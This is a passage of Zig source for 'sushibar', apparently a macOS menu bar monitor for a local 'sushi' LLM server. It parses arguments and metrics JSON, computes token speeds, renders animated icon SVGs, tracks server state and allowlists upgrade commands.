//! The decisions of `sushibar` that need no AppKit: arguments, the title and menu a server state earns, the
//! metrics reading, pid-file verdicts. MLX-free, so `zig build test-host` covers it.
const std = @import("std");
const builtin = @import("builtin");

const default_port_mod = @import("../default_port.zig");
const download_progress = @import("../download_progress.zig");
const json_text = @import("../text/json_text.zig");
const expectError = @import("../test_expect.zig").expectError;
pub const default_port = default_port_mod.port;

/// Drops any incomplete or stray trailing UTF-8 sequence so truncated slices stay valid UTF-8 for AppKit.
fn trimIncompleteUtf8(s: []const u8) []const u8 {
    if (s.len == 0) return s;
    var i = s.len - 1;
    var cont: usize = 0;
    while ((s[i] & 0xC0) == 0x80) {
        cont += 1;
        if (i == 0 or cont >= 4) return s[0..i];
        i -= 1;
    }
    const seq_len = std.unicode.utf8ByteSequenceLength(s[i]) catch return s[0..i];
    return if (i + seq_len > s.len) s[0..i] else s[0 .. i + seq_len];
}

/// Fixed-capacity UTF-8 string that truncates cleanly on a character boundary so `objc.nsText` never receives
/// invalid UTF-8 and returns `nil`.
pub fn FixedStr(comptime N: usize) type {
    return struct {
        buf: [N]u8 = undefined,
        len: usize = 0,

        pub fn set(self: *@This(), s: []const u8) void {
            const cut = trimIncompleteUtf8(s[0..@min(s.len, N)]);
            self.len = cut.len;
            @memcpy(self.buf[0..self.len], cut);
        }

        pub fn get(self: *const @This()) []const u8 {
            return self.buf[0..self.len];
        }
    };
}

pub const Reason = enum { unknown_argument, missing_value, bad_port };
pub const RunArgs = struct {
    port: ?u16 = null,
    /// Arguments after `--`, forwarded verbatim to `sushi --serve`.
    server_tail: []const []const u8 = &.{},
};
pub const Command = union(enum) {
    run: RunArgs,
    help,
    refused: struct { arg: []const u8, reason: Reason },
};

pub fn parseArgs(args: []const []const u8) Command {
    var port: ?u16 = null;
    var tail: []const []const u8 = &.{};
    var refusal: ?Command = null;
    var i: usize = 0;
    while (i < args.len) : (i += 1) {
        const a = args[i];
        if (std.mem.eql(u8, a, "--")) {
            tail = args[i + 1 ..];
            break;
        }
        if (std.mem.eql(u8, a, "--help") or std.mem.eql(u8, a, "-h")) return .help;
        if (refusal != null) continue;
        if (std.mem.eql(u8, a, "--port")) {
            if (i + 1 >= args.len) {
                refusal = .{ .refused = .{ .arg = a, .reason = .missing_value } };
                continue;
            }
            if (std.mem.eql(u8, args[i + 1], "--help") or std.mem.eql(u8, args[i + 1], "-h")) return .help;
            i += 1;
            port = parsePort(args[i]) orelse {
                refusal = .{ .refused = .{ .arg = a, .reason = .bad_port } };
                continue;
            };
        } else if (std.mem.startsWith(u8, a, "--port=")) {
            port = parsePort(a["--port=".len..]) orelse {
                refusal = .{ .refused = .{ .arg = "--port", .reason = .bad_port } };
                continue;
            };
        } else refusal = .{ .refused = .{ .arg = a, .reason = .unknown_argument } };
    }
    return refusal orelse .{ .run = .{ .port = port, .server_tail = tail } };
}

fn parsePort(text: []const u8) ?u16 {
    if (text.len == 0) return null;
    for (text) |c| if (!std.ascii.isDigit(c)) return null;
    const n = std.fmt.parseInt(u16, text, 10) catch return null;
    return if (n == 0) null else n;
}

/// An ssh login has no window server to draw a menu bar item in.
pub fn guiSession(ssh_connection: ?[]const u8, ssh_tty: ?[]const u8) bool {
    const none: []const u8 = "";
    return (ssh_connection orelse none).len == 0 and (ssh_tty orelse none).len == 0;
}

// ── What the server says ─────────────────────────────────────────────────

pub const Link = enum {
    offline,
    /// 401 or 403: `--api-key --api-key-strict` keeps the feeds from us.
    unauthorized,
    /// 503: the server runs with `--no-metrics`.
    metrics_off,
    /// A sushi listens on the port and does not answer in time.
    silent,
    up,
};

pub const Row = struct { request_id: u64, generated: u64 };

/// A request's prompt read, as `/metrics.json` reports it while the request's phase is `prefill`: prompt tokens in
/// all, those the prefix cache restored, those read so far (the restored included) and the ms spent reading.
pub const Prefill = struct { total: u64 = 0, cache: u64 = 0, processed: u64 = 0, time_ms: u64 = 0 };

/// What the menu bar shows of a prompt read: the share of its work measured, `(processed - cache) / (total - cache)`,
/// as a fraction for the fish and as a whole percent (floored) for the readout. A prompt wholly restored is 100.
pub const Read = struct { fraction: f32, percent: u8 };

pub fn readOf(p: Prefill) Read {
    const work = p.total -| p.cache;
    if (work == 0) return if (p.total == 0) .{ .fraction = 0, .percent = 0 } else .{ .fraction = 1, .percent = 100 };
    const done = @min(p.processed, p.total) -| p.cache;
    return .{
        .fraction = @floatCast(@as(f64, @floatFromInt(done)) / @as(f64, @floatFromInt(work))),
        .percent = @intCast(@as(u128, done) * 100 / work),
    };
}

/// A row's `prefill` object, read field by field: a read only where each number is whole and not negative (a
/// fractional millisecond count is floored), so a value the client cannot use costs it the read, never the answer.
fn prefillOf(v: std.json.Value) ?Prefill {
    const obj = switch (v) {
        .object => |o| o,
        else => return null,
    };
    var out: Prefill = .{};
    inline for (.{ "total", "cache", "processed", "time_ms" }) |name| {
        if (obj.get(name)) |n| @field(out, name) = switch (n) {
            .integer => |i| std.math.cast(u64, i) orelse return null,
            .float => |f| blk: {
                if (!(f >= 0) or f >= 0x1p64) return null;
                const floored = @floor(f);
                if (comptime !std.mem.eql(u8, name, "time_ms")) {
                    if (floored != f) return null;
                }
                break :blk @intFromFloat(floored);
            },
            else => return null,
        };
    }
    return out;
}

fn tokensLeft(p: Prefill) u64 {
    return p.total - @min(p.processed, p.total);
}

/// A read under way shows before one still queued (no chunk timed yet), then the one with the most left.
fn showsBefore(a: Prefill, b: Prefill) bool {
    if ((a.time_ms > 0) != (b.time_ms > 0)) return a.time_ms > 0;
    return tokensLeft(a) > tokensLeft(b);
}

/// One `/metrics.json?since=` answer, reduced to what the title needs.
pub const Sample = struct {
    link: Link = .offline,
    decoding: []const Row = &.{},
    prefilling: bool = false,
    /// The prompt read with the most tokens left, where the server reports reads.
    read: ?Read = null,
    /// The newest finished request that generated tokens: `generated_tokens / decode_seconds`.
    finished_tps: ?f64 = null,
    /// The newest finished request's prompt speed: `prompt_tokens / prefill_seconds` (`prompt_tokens` excludes the restored).
    finished_prefill_tps: ?f64 = null,
    newest_finished_ms: i64 = 0,
    mem_mb: ?u64 = null,
    gpu_mhz: ?u64 = null,
    gpu_pct: ?u64 = null,
    /// `history` samples newer than the request's `since`.
    hist: []const Hist = &.{},
};

pub const Hist = struct { t_ms: i64, gen: u64 };

const Wire = struct {
    gauges: struct {
        requests_prefilling: u64 = 0,
        memory_mb: u64 = 0,
        gpu_clock_mhz: u64 = 0,
        gpu_utilization_pct: u64 = 0,
    } = .{},
    sessions: []const struct { request_id: u64 = 0, phase: []const u8 = "", generated_tokens: u64 = 0, prefill: ?std.json.Value = null } = &.{},
    requests: []const struct {
        t_ms: i64 = 0,
        prompt_tokens: u64 = 0,
        cached_tokens: u64 = 0,
        outcome: []const u8 = "",
        prefill_seconds: f64 = 0,
        generated_tokens: u64 = 0,
        decode_seconds: f64 = 0,
    } = &.{},
    history: ?struct { fields: []const []const u8 = &.{}, samples: []const []const f64 = &.{} } = null,
};

/// The sample of an answer `parseMetrics` cannot read: the server answers, with nothing of it shown.
pub fn unreadable(link: Link) Sample {
    return .{ .link = link };
}

fn nonZero(v: u64) ?u64 {
    return if (v == 0) null else v;
}

pub fn parseMetrics(arena: std.mem.Allocator, body: []const u8) !Sample {
    const wire = try std.json.parseFromSliceLeaky(Wire, arena, body, .{ .ignore_unknown_fields = true });
    var out: Sample = .{
        .link = .up,
        .prefilling = wire.gauges.requests_prefilling > 0,
        .mem_mb = nonZero(wire.gauges.memory_mb),
        .gpu_mhz = nonZero(wire.gauges.gpu_clock_mhz),
        .gpu_pct = if (wire.gauges.gpu_clock_mhz > 0 or wire.gauges.gpu_utilization_pct > 0) wire.gauges.gpu_utilization_pct else null,
    };
    var rows: std.ArrayList(Row) = .empty;
    var longest: ?Prefill = null;
    for (wire.sessions) |s| {
        if (std.mem.eql(u8, s.phase, "decode")) try rows.append(arena, .{ .request_id = s.request_id, .generated = s.generated_tokens });
        if (!std.mem.eql(u8, s.phase, "prefill")) continue;
        out.prefilling = true;
        const p = prefillOf(s.prefill orelse continue) orelse continue;
        if (p.total == 0) continue;
        if (longest == null or showsBefore(p, longest.?)) {
            longest = p;
        }
    }
    if (longest) |p| {
        out.read = readOf(p);
    }
    out.decoding = rows.items;
    var newest_speed_ms: i64 = std.math.minInt(i64);
    var newest_prefill_ms: i64 = std.math.minInt(i64);
    for (wire.requests) |r| {
        out.newest_finished_ms = @max(out.newest_finished_ms, r.t_ms);
        // `prompt_tokens` already excludes the restored ones; a mostly restored prompt says little about speed.
        const computed = r.prompt_tokens;
        if (std.mem.eql(u8, r.outcome, "ok") and r.t_ms >= newest_prefill_ms and computed > 0 and r.cached_tokens <= computed and r.prefill_seconds > 0) {
            const tps = @as(f64, @floatFromInt(computed)) / r.prefill_seconds;
            if (std.math.isFinite(tps)) {
                newest_prefill_ms = r.t_ms;
                out.finished_prefill_tps = tps;
            }
        }
        if (r.generated_tokens == 0 or r.decode_seconds <= 0 or r.t_ms < newest_speed_ms) continue;
        const tps = @as(f64, @floatFromInt(r.generated_tokens)) / r.decode_seconds;
        if (!std.math.isFinite(tps)) continue;
        newest_speed_ms = r.t_ms;
        out.finished_tps = tps;
    }
    if (wire.history) |h| {
        const ti = fieldIndex(h.fields, "t_ms");
        const gi = fieldIndex(h.fields, "gen_tokens");
        if (ti != null and gi != null) {
            var list: std.ArrayList(Hist) = .empty;
            for (h.samples) |row| {
                if (row.len <= @max(ti.?, gi.?)) continue;
                const t = row[ti.?];
                const g = row[gi.?];
                // Skip non-finite or out-of-range floats so @intFromFloat never triggers UB.
                if (!(t >= -0x1p63 and t < 0x1p63) or !std.math.isFinite(g) or g >= 0x1p64) continue;
                try list.append(arena, .{ .t_ms = @intFromFloat(t), .gen = @intFromFloat(@max(0.0, g)) });
            }
            out.hist = list.items;
        }
    }
    return out;
}

fn fieldIndex(fields: []const []const u8, name: []const u8) ?usize {
    for (fields, 0..) |f, i| if (std.mem.eql(u8, f, name)) return i;
    return null;
}

pub const max_pack_repo = 128;
pub const max_pack_command = "sushi pull ".len + max_pack_repo;

/// Strict validation of a pack's `beamster/<repo>` identifier shared with `cli` and `download_progress`.
pub fn validPackRepo(repo: []const u8) bool {
    return repo.len <= max_pack_repo and download_progress.validRepo(download_progress.default_org, repo);
}

/// Builds the hardcoded `"sushi pull <repo>"` command from a strictly validated `beamster/<repo>` string.
/// Returns null for any unvalidated, empty, oversized, or malicious repo so nothing unsafe reaches the clipboard.
pub fn formatPackPullCommand(buf: []u8, repo: []const u8) ?[]const u8 {
    if (!validPackRepo(repo)) return null;
    return std.fmt.bufPrint(buf, "sushi pull {s}", .{repo}) catch null;
}

/// `meta.pack_update` of a `/v1/models` row: a newer pack revision is published.
/// Any server-supplied `command` field is ignored; `sushibar` constructs `"sushi pull <repo>"` from validated `repo`.
pub const PackUpdate = struct { current: []const u8 = "", latest: []const u8 = "", repo: []const u8 = "" };

/// `meta.loop` of a `/v1/models` row when looped reasoning is active on the ready model.
pub const LoopInfo = struct {
    active: bool = false,
    depth: u32 = 0,
    cd_omega: f64 = 0,
};

pub const ModelState = struct {
    ready: ?[]const u8 = null,
    loading: ?[]const u8 = null,
    pack_update: ?PackUpdate = null,
    loop: ?LoopInfo = null,
};

fn loopOf(val: std.json.Value) ?LoopInfo {
    const obj = switch (val) {
        .object => |o| o,
        else => return null,
    };
    const active = switch (obj.get("active") orelse return null) {
        .bool => |b| b,
        else => return null,
    };
    if (!active) return null;
    const depth: u32 = switch (obj.get("depth") orelse return null) {
        .integer => |n| blk: {
            const d = std.math.cast(u32, n) orelse return null;
            if (d == 0) return null;
            break :blk d;
        },
        else => return null,
    };
    const cd_raw: f64 = if (obj.get("cd_omega")) |cv| switch (cv) {
        .float => |f| f,
        .integer => |n| @floatFromInt(n),
        else => 0,
    } else 0;
    return .{
        .active = true,
        .depth = depth,
        .cd_omega = if (std.math.isFinite(cd_raw) and cd_raw > 0) cd_raw else 0,
    };
}

/// Which model `/v1/models` lists as ready, and which as loading.
pub fn parseModelState(arena: std.mem.Allocator, body: []const u8) !ModelState {
    const List = struct { data: []const struct {
        id: []const u8 = "",
        state: []const u8 = "",
        meta: struct {
            pack_update: ?PackUpdate = null,
            loop: ?std.json.Value = null,
        } = .{},
    } = &.{} };
    const list = try std.json.parseFromSliceLeaky(List, arena, body, .{ .ignore_unknown_fields = true });
    var out: ModelState = .{};
    for (list.data) |m| {
        if (out.ready == null and std.mem.eql(u8, m.state, "ready")) {
            out.ready = m.id;
            if (m.meta.pack_update) |u| if (u.latest.len > 0 and validPackRepo(u.repo)) {
                out.pack_update = u;
            };
            if (m.meta.loop) |lv| out.loop = loopOf(lv);
        }
        if (out.loading == null and std.mem.eql(u8, m.state, "loading")) out.loading = m.id;
    }
    return out;
}

/// The id of the first model `/v1/models` lists as `ready`.
pub fn parseReadyModel(arena: std.mem.Allocator, body: []const u8) !?[]const u8 {
    const List = struct { data: []const struct { id: []const u8 = "", state: []const u8 = "" } = &.{} };
    const list = try std.json.parseFromSliceLeaky(List, arena, body, .{ .ignore_unknown_fields = true });
    for (list.data) |m| if (std.mem.eql(u8, m.state, "ready")) return m.id;
    return null;
}

pub const View = struct {
    link: Link,
    decoding: bool = false,
    prefilling: bool = false,
    read: ?Read = null,
    live: ?f64 = null,
    last: ?f64 = null,
    update_waiting: bool = false,
};

/// Turns polls into the live decode speed (tokens added to the decoding rows over the wall time between two
/// polls) and remembers the last finished request's speed.
pub const Tracker = struct {
    prev: [32]Row = undefined,
    prev_n: usize = 0,
    prev_ms: i64 = 0,
    since_ms: i64 = 0,
    decoding: bool = false,
    prefilling: bool = false,
    read: ?Read = null,
    live: ?f64 = null,
    last: ?f64 = null,
    last_prefill: ?f64 = null,
    /// `now_ms` is read before the request went out, so the next `since` cannot skip a request.
    pub fn observe(self: *Tracker, now_ms: i64, sample: Sample) void {
        const prev_live = self.live;
        self.live = null;
        self.decoding = sample.decoding.len > 0;
        self.prefilling = sample.prefilling;
        self.read = sample.read;
        if (sample.link == .up) {
            self.since_ms = @max(sample.newest_finished_ms, now_ms);
            if (sample.finished_tps) |t| self.last = t;
            if (sample.finished_prefill_tps) |t| self.last_prefill = t;
            const dt_ms = now_ms - self.prev_ms;
            // A poll woken just after the last one spans too few steps to read a speed: keep it and the baseline.
            // A negative dt (backward clock jump) must fall through to re-anchor prev_ms instead of freezing live.
            if (self.decoding and self.prev_n > 0 and dt_ms >= 0 and dt_ms < poll_fast_ms / 2) {
                self.live = prev_live;
                return;
            }
            if (self.prev_n > 0 and dt_ms > 0) {
                var added: u64 = 0;
                var matched = false;
                for (sample.decoding) |row| for (self.prev[0..self.prev_n]) |p| {
                    if (p.request_id != row.request_id) continue;
                    if (row.generated >= p.generated) {
                        added +|= row.generated - p.generated;
                        matched = true;
                    }
                    break;
                };
                if (matched) self.live = @as(f64, @floatFromInt(added)) * 1000.0 / @as(f64, @floatFromInt(dt_ms));
            }
        }
        self.prev_n = @min(sample.decoding.len, self.prev.len);
        @memcpy(self.prev[0..self.prev_n], sample.decoding[0..self.prev_n]);
        self.prev_ms = now_ms;
    }

    /// The view: the shown read is the last report's, never moved on between reports.
    pub fn view(self: *const Tracker, link: Link) View {
        return .{
            .link = link,
            .decoding = self.decoding,
            .prefilling = self.prefilling,
            .read = self.read,
            .live = self.live,
            .last = self.last,
        };
    }
};

fn speedText(buf: []u8, tps: f64) []const u8 {
    // Decided after rounding to one decimal, so 99.96 reads 100 and not 100.0.
    return (if (@round(tps * 10) >= 1000)
        std.fmt.bufPrint(buf, "{d:.0}", .{tps})
    else
        std.fmt.bufPrint(buf, "{d:.1}", .{tps})) catch "?";
}

/// The menu bar's stacked readout beside the icon: `READ` over a prompt read's percentage (an ellipsis until the
/// first report), else `TOK/S` over the live speed; each line at most
/// `readout_max` characters. Otherwise the icon stands alone.
pub const Readout = struct { caption: []const u8, value: []const u8 };
pub const readout_max = 6;
/// No readout: the icon alone.
pub const readout_none: Readout = .{ .caption = "", .value = "" };
/// READ's value until the server has reported the read.
pub const readout_pending = "\u{2026}";

pub fn readout(buf: *[2 * readout_max + 8]u8, v: View) Readout {
    if (v.link != .up) return readout_none;
    if (v.read != null or v.prefilling) {
        const r = v.read orelse return .{ .caption = "READ", .value = readout_pending };
        return .{ .caption = "READ", .value = std.fmt.bufPrint(buf, "{d}%", .{r.percent}) catch readout_pending };
    }
    if (v.decoding) if (v.live) |t| return .{ .caption = "TOK/S", .value = speedText(buf, t) };
    return readout_none;
}

/// The menu bar icon: the outline template while no server answers; once one does, the colour box with its slot lit
/// green and a grey striped fish (no model), a fish filling orange from its lower left (a model loading) or the whole
/// sushi (a model ready).
pub const Icon = enum { outline, empty, loading, ready };

/// The loading icon's animation: its orange sweeps toward the top right and back while the slot blinks.
pub const loading_frames = 12;
pub const loading_frame_s: f64 = 0.1;

/// Where a frame's orange gives way to white, as the gradient's two stops, and whether its slot is lit.
pub const LoadingFrame = struct { orange_at: f32, white_at: f32, lit: bool };

pub fn loadingFrame(i: usize) LoadingFrame {
    const half = loading_frames / 2;
    const k = i % loading_frames;
    const t = @as(f32, @floatFromInt(if (k <= half) k else loading_frames - k)) / half;
    return .{ .orange_at = 0.05 + 0.4 * t, .white_at = 0.60 + 0.4 * t, .lit = (k / 3) % 2 == 0 };
}

const loading_stops = "<stop offset=\"0.05\" stop-color=\"#ff7a3a\"/><stop offset=\"0.60\" stop-color=\"#fff\"/>";
const slot_lit = "fill=\"#39ff6a\"";
const slot_dim = "fill=\"#1c6b30\"";

/// Frame `i` of the loading icon, from the static icon (frame 0) with its gradient stops and slot colour replaced.
pub fn loadingSvg(buf: []u8, svg: []const u8, i: usize) ![]const u8 {
    const stops = std.mem.indexOf(u8, svg, loading_stops) orelse return error.LoadingIconChanged;
    const slot = std.mem.indexOfPos(u8, svg, stops, slot_lit) orelse return error.LoadingIconChanged;
    const f = loadingFrame(i);
    var w: std.Io.Writer = .fixed(buf);
    try w.writeAll(svg[0..stops]);
    try w.print("<stop offset=\"{d:.2}\" stop-color=\"#ff7a3a\"/><stop offset=\"{d:.2}\" stop-color=\"#fff\"/>", .{ f.orange_at, f.white_at });
    try w.writeAll(svg[stops + loading_stops.len .. slot]);
    try w.writeAll(if (f.lit) slot_lit else slot_dim);
    try w.writeAll(svg[slot + slot_lit.len ..]);
    return w.buffered();
}

/// The generating icon: the ready sushi with its slot blinking, lit then dim, `generating_blink_s` each.
pub const generating_blink_s: f64 = 0.5;

pub fn generatingSvg(buf: []u8, svg: []const u8, lit: bool) ![]const u8 {
    const slot = std.mem.indexOf(u8, svg, slot_lit) orelse return error.ReadyIconChanged;
    var w: std.Io.Writer = .fixed(buf);
    try w.writeAll(svg[0..slot]);
    try w.writeAll(if (lit) slot_lit else slot_dim);
    try w.writeAll(svg[slot + slot_lit.len ..]);
    return w.buffered();
}

/// The reading icon: the ready sushi whose fish fills with green, left to right, as a prompt is read. A fraction maps
/// to the step read so far, so the fill never runs ahead of the server's count.
pub const reading_steps = 50;

pub fn readingStep(fraction: f32) usize {
    const f = std.math.clamp(fraction, 0, 1);
    return @intFromFloat(@floor(f * reading_steps));
}

/// Where step `i`'s green ends, as a fraction of the fish's width.
pub fn readingEdge(i: usize) f32 {
    return @as(f32, @floatFromInt(@min(i, reading_steps))) / reading_steps;
}

const fish_gradient_start = "<linearGradient id=\"fish\"";
const fish_fill = "fill=\"url(#fish)\" stroke=\"#b03f14\"";
const fish_stripes_start = "<path d=\"M6.8 4.2";

/// Step `i` of the reading icon, from the ready icon: the fish's gradient becomes a lit green up to the step's edge
/// (deep at the tail, brightest at the edge, like an LED bar) and pale beyond it, its outline green, its stripes gone.
pub fn readingSvg(buf: []u8, svg: []const u8, i: usize) ![]const u8 {
    const grad = std.mem.indexOf(u8, svg, fish_gradient_start) orelse return error.ReadingIconChanged;
    const grad_end = (std.mem.indexOfPos(u8, svg, grad, "</linearGradient>") orelse return error.ReadingIconChanged) + "</linearGradient>".len;
    const fill = std.mem.indexOfPos(u8, svg, grad_end, fish_fill) orelse return error.ReadingIconChanged;
    const stripes = std.mem.indexOfPos(u8, svg, fill, fish_stripes_start) orelse return error.ReadingIconChanged;
    const stripes_end = (std.mem.indexOfPos(u8, svg, stripes, "/>") orelse return error.ReadingIconChanged) + 2;
    const at = readingEdge(i);
    var w: std.Io.Writer = .fixed(buf);
    try w.writeAll(svg[0..grad]);
    try w.print("<linearGradient id=\"read\" x1=\"0\" y1=\"0\" x2=\"1\" y2=\"0\"><stop offset=\"0\" stop-color=\"#0fa83a\"/>" ++
        "<stop offset=\"{d:.3}\" stop-color=\"#6bff96\"/><stop offset=\"{d:.3}\" stop-color=\"#f2f4f6\"/>" ++
        "<stop offset=\"1\" stop-color=\"#d9dde2\"/></linearGradient>", .{ at, at });
    try w.writeAll(svg[grad_end..fill]);
    try w.writeAll("fill=\"url(#read)\" stroke=\"#0b7a2e\"");
    try w.writeAll(svg[fill + fish_fill.len .. stripes]);
    try w.writeAll(svg[stripes_end..]);
    return w.buffered();
}

/// What `/v1/models` says of the watched server's model, as the header card reads it.
pub const ModelSeen = struct { ready: bool = false, loading: bool = false };

pub fn iconFor(link: Link, model: ModelSeen) Icon {
    if (!answering(link)) return .outline;
    return if (model.ready) .ready else if (model.loading) .loading else .empty;
}

/// A server replied, whatever it said.
pub fn answering(link: Link) bool {
    return link != .offline and link != .silent;
}

/// The orange mark on the menu bar icon: a state that wants a look, in place of words in the title.
pub fn badge(link: Link, port_taken: bool, crashed: bool) bool {
    return switch (link) {
        .silent, .unauthorized => true,
        .offline => port_taken or crashed,
        .up, .metrics_off => false,
    };
}

/// A server that was answering is gone and nothing sushibar did explains it.
pub fn stoppedUnexpectedly(was_answering: bool, link: Link, we_stopped: bool, reaped: bool) bool {
    return was_answering and link == .offline and !we_stopped and !reaped;
}

/// Follows the watched port from refresh to refresh. A server sushibar started is reaped, and its exit reported,
/// as soon as it ends, while the poll can still read it answering for a while after.
pub const Watch = struct {
    port: u16 = 0,
    answering: bool = false,
    reaped_port: u16 = 0,
    reaped_until_ms: i64 = 0,
    /// Its server went away on its own: the icon's badge, until a server answers there or Start is pressed.
    crashed_port: u16 = 0,
    /// The port whose crash badge an answering server just cleared, until `takeRecovered` reads it.
    recovered_port: u16 = 0,

    const reaped_quiet_ms: i64 = 30_000;

    pub fn reaped(self: *Watch, port: u16, now_ms: i64) void {
        self.reaped_port = port;
        self.reaped_until_ms = now_ms + reaped_quiet_ms;
        self.crashed_port = port;
    }

    pub fn started(self: *Watch, port: u16) void {
        if (self.crashed_port == port) self.crashed_port = 0;
    }

    pub fn takeRecovered(self: *Watch) u16 {
        defer self.recovered_port = 0;
        return self.recovered_port;
    }

    pub fn crashed(self: *const Watch, port: u16) bool {
        return self.crashed_port == port;
    }

    /// The watched `port` reads `link` now: true when its server went away and neither the user's Stop
    /// (`we_stopped`) nor a reaped exit explains it.
    pub fn observe(self: *Watch, port: u16, link: Link, now_ms: i64, we_stopped: bool) bool {
        if (self.port != port) {
            self.port = port;
            self.answering = false;
        }
        const reaped_here = self.reaped_port == port and now_ms < self.reaped_until_ms;
        const gone = stoppedUnexpectedly(self.answering, link, we_stopped, reaped_here);
        if (gone) self.crashed_port = port;
        // Answering before the reaped server was seen gone is the poll not having caught up yet.
        if (answering(link) and !reaped_here and self.crashed_port == port) {
            self.crashed_port = 0;
            self.recovered_port = port;
        }
        if (reaped_here and link == .offline) self.reaped_port = 0;
        self.answering = answering(link);
        return gone;
    }
};

pub const Activity = struct { link: Link, decoding: bool = false, menu_open: bool = false, changing: bool = false };

pub const poll_fast_ms: i64 = 1000;
pub const poll_idle_ms: i64 = 5000;
pub const poll_offline_ms: i64 = 10_000;

/// The wait before the next poll: a second while a request runs, the menu is open or a start, stop, load or update
/// is under way; longer while the server idles; longest while nothing answers.
pub fn pollWaitMs(a: Activity) i64 {
    if (a.decoding or a.menu_open or a.changing) return poll_fast_ms;
    return if (answering(a.link)) poll_idle_ms else poll_offline_ms;
}

pub const models_every = 5;

/// `/v1/models` is asked each poll until a model is ready and while one loads, else every `models_every`-th poll.
pub fn modelsDue(polls_since: u32, ready: bool, loading: bool) bool {
    return !ready or loading or polls_since >= models_every;
}

pub const scan_every = 5;

/// The process scan runs each poll while the server does not answer in full (a silent sushi and a port taken are
/// told apart by it; a 401 needs the pid whose argv holds the key) or the menu is open, else every `scan_every`-th.
pub fn scanDue(polls_since: u32, link: Link, menu_open: bool) bool {
    return (link != .up and link != .metrics_off) or menu_open or polls_since >= scan_every;
}

/// The HTTP status of a poll, or null when nothing answered in time.
pub fn linkFor(status: ?u16) Link {
    return switch (status orelse return .offline) {
        200 => .up,
        401, 403 => .unauthorized,
        503 => .metrics_off,
        else => .offline,
    };
}

// ── Version and update ───────────────────────────────────────────────────

/// `sushi --version` prints `sushi <version>` after any `[mem]` lines the engine logs to stderr.
pub fn parseVersionOutput(text: []const u8) ?[]const u8 {
    var lines = std.mem.splitScalar(u8, text, '\n');
    while (lines.next()) |line| {
        var words = std.mem.tokenizeScalar(u8, line, ' ');
        if (!std.mem.eql(u8, words.next() orelse continue, "sushi")) continue;
        return words.next();
    }
    return null;
}

pub const Check = union(enum) { available: []const u8, up_to_date, failed: []const u8 };

/// What `sushi update --check` says: `sushi X is available (this is Y): …` or `sushi X is up to date (…)`,
/// after whatever the engine logs first.
pub fn parseCheck(text: []const u8) Check {
    var lines = std.mem.splitScalar(u8, text, '\n');
    while (lines.next()) |raw| {
        const line = std.mem.trim(u8, raw, " \r");
        if (line.len == 0) continue;
        var words = std.mem.tokenizeScalar(u8, line, ' ');
        if (!std.mem.eql(u8, words.next() orelse "", "sushi")) continue;
        const v = words.next() orelse continue;
        const rest = words.rest();
        if (std.mem.startsWith(u8, rest, "is available")) return .{ .available = v };
        if (std.mem.startsWith(u8, rest, "is up to date")) return .up_to_date;
    }
    return .{ .failed = failureLine(text) };
}

/// Why a sushi command failed: its last `update:` or `error:` line, else its last line that is not a log header.
pub fn failureLine(text: []const u8) []const u8 {
    var lines = std.mem.splitScalar(u8, text, '\n');
    var tagged: []const u8 = "";
    var last: []const u8 = "";
    while (lines.next()) |raw| {
        const line = std.mem.trim(u8, raw, " \r");
        if (line.len == 0 or std.mem.startsWith(u8, line, "──") or std.mem.startsWith(u8, line, "[mem]")) continue;
        last = line;
        if (std.mem.startsWith(u8, line, "update:") or std.mem.startsWith(u8, line, "error:")) tagged = line;
    }
    if (tagged.len > 0) return tagged;
    return if (last.len == 0) "no answer" else last;
}

/// `text` cut to at most `max` bytes on a character boundary, with an ellipsis when it was cut.
pub fn fitNote(buf: []u8, text: []const u8, max: usize) []const u8 {
    const cap = @min(max, buf.len);
    if (text.len <= cap) {
        @memcpy(buf[0..text.len], text);
        return buf[0..text.len];
    }
    const ellipsis = "…";
    if (cap < ellipsis.len) {
        var n = cap;
        while (n > 0 and (text[n] & 0xC0) == 0x80) n -= 1;
        @memcpy(buf[0..n], text[0..n]);
        return buf[0..n];
    }
    var n = cap - ellipsis.len;
    while (n > 0 and (text[n] & 0xC0) == 0x80) n -= 1;
    @memcpy(buf[0..n], text[0..n]);
    @memcpy(buf[n..][0..ellipsis.len], ellipsis);
    return buf[0 .. n + ellipsis.len];
}

pub const brew_upgrade_command = "brew upgrade sushi";
pub const cli_upgrade_command = "sushi update";

/// The fixed set of release-upgrade commands `sushibar` will ever show or copy to the clipboard.
pub const UpgradeCommand = enum {
    none,
    brew,
    cli,

    pub fn text(self: UpgradeCommand) ?[]const u8 {
        return switch (self) {
            .none => null,
            .brew => brew_upgrade_command,
            .cli => cli_upgrade_command,
        };
    }
};

/// Maps a server-supplied `/props.update.command` onto the hardcoded allowlist; anything else is `.none`.
pub fn safeUpgradeCommand(raw: ?[]const u8) UpgradeCommand {
    const cmd = raw orelse return .none;
    if (std.mem.eql(u8, cmd, brew_upgrade_command)) return .brew;
    if (std.mem.eql(u8, cmd, cli_upgrade_command)) return .cli;
    return .none;
}

/// The `update` object of `/props`.
pub const PropsUpdate = struct {
    current: []const u8 = "",
    latest: ?[]const u8 = null,
    available: bool = false,
    command: ?[]const u8 = null,
    err: ?[]const u8 = null,
    url: ?[]const u8 = null,
};

pub fn parseProps(arena: std.mem.Allocator, body: []const u8) !?PropsUpdate {
    const PropsWire = struct {
        update: ?struct {
            current: []const u8 = "",
            latest: ?[]const u8 = null,
            available: bool = false,
            command: ?[]const u8 = null,
            @"error": ?[]const u8 = null,
            url: ?[]const u8 = null,
        } = null,
    };
    const w = try std.json.parseFromSliceLeaky(PropsWire, arena, body, .{ .ignore_unknown_fields = true });
    const u = w.update orelse return null;
    return .{
        .current = u.current,
        .latest = u.latest,
        .available = u.available,
        .command = safeUpgradeCommand(u.command).text(),
        .err = u.@"error",
        .url = u.url,
    };
}

pub const releases_url = "https://github.com/beamivalice/sushi/releases/latest";

/// Where "X available" leads: the release page the server's check found, else the project's latest release.
pub fn releaseNotesUrl(props_url: []const u8) []const u8 {
    return if (std.mem.startsWith(u8, props_url, "https://")) props_url else releases_url;
}

pub fn isBrewKeg(real_path: []const u8) bool {
    return std.mem.indexOf(u8, real_path, "/Cellar/sushi/") != null;
}

/// `name` under brew's stable `opt/sushi/libexec` link of the keg `real_path` lives in; null outside a keg.
pub fn brewOptPath(buf: []u8, real_path: []const u8, name: []const u8) ?[]const u8 {
    const marker = "/Cellar/sushi/";
    const i = std.mem.indexOf(u8, real_path, marker) orelse return null;
    return std.fmt.bufPrint(buf, "{s}/opt/sushi/libexec/{s}", .{ real_path[0..i], name }) catch null;
}

pub const UpdatePath = enum { none, server, cli, brew };

pub const UpdateAsk = struct {
    available: bool,
    link: Link,
    /// `/props.update.command` names a brew upgrade.
    server_command: bool = false,
    /// The sushi beside sushibar lives in a Homebrew keg.
